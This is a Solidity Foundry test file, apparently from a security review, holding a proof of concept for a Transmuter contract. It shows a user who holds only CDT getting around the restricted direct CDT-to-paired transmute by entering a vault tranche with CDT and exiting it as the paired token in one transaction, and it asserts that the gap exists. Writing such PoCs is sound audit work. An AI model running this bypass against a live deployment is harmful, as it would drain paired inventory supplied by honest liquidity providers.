// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {TransmuterTest} from "./Transmuter.t.sol";
import {Transmuter} from "../contracts/Transmuter.sol";

/// PoC (2026-10-07): can a wallet CDT holder convert CDT -> paired 1:1 in one
/// tx via enterVault(CDT) + exitVault(PAIRED), bypassing the transmute STEP-1
/// CDT->paired restriction, while the launch deposit gates are open?
contract PocCdtToPairedViaTranche is TransmuterTest {
    function test_poc_cdtInPairedOut_sameTx() public {
        // An honest LP supplies paired inventory.
        bytes32[] memory a = new bytes32[](1);
        bool[] memory j = new bool[](1);
        uint256[] memory v = new uint256[](1);
        a[0] = ASSET;
        v[0] = 1000e18;
        vm.startPrank(BOB);
        paired.approve(address(tr), 1000e18);
        tr.enterVault(BOB, 0, 1000e18, a, j, v, bytes32(0));
        vm.stopPrank();

        // CAROL holds only wallet CDT; direct transmute(cdtIn=true) is restricted.
        vm.prank(CAROL);
        vm.expectRevert();
        tr.transmute(true, 100e18, CAROL);

        uint256 cdtBefore = cdt.balanceOf(CAROL);
        uint256 pairedBefore = paired.balanceOf(CAROL);
        v[0] = 100e18;
        vm.startPrank(CAROL);
        cdt.approve(address(tr), 100e18);
        tr.enterVault(CAROL, 100e18, 0, a, j, v, bytes32(0));
        uint256 shares = tr.userTranches(CAROL, ASSET, false);
        v[0] = shares;
        tr.exitVault(CAROL, CAROL, a, j, v, Transmuter.WithdrawAs.PAIRED);
        vm.stopPrank();

        uint256 cdtSpent = cdtBefore - cdt.balanceOf(CAROL);
        uint256 pairedGot = paired.balanceOf(CAROL) - pairedBefore;
        emit log_named_uint("cdt spent", cdtSpent);
        emit log_named_uint("paired received", pairedGot);
        assertGt(pairedGot, 0, "no paired out => gap closed");
    }
}
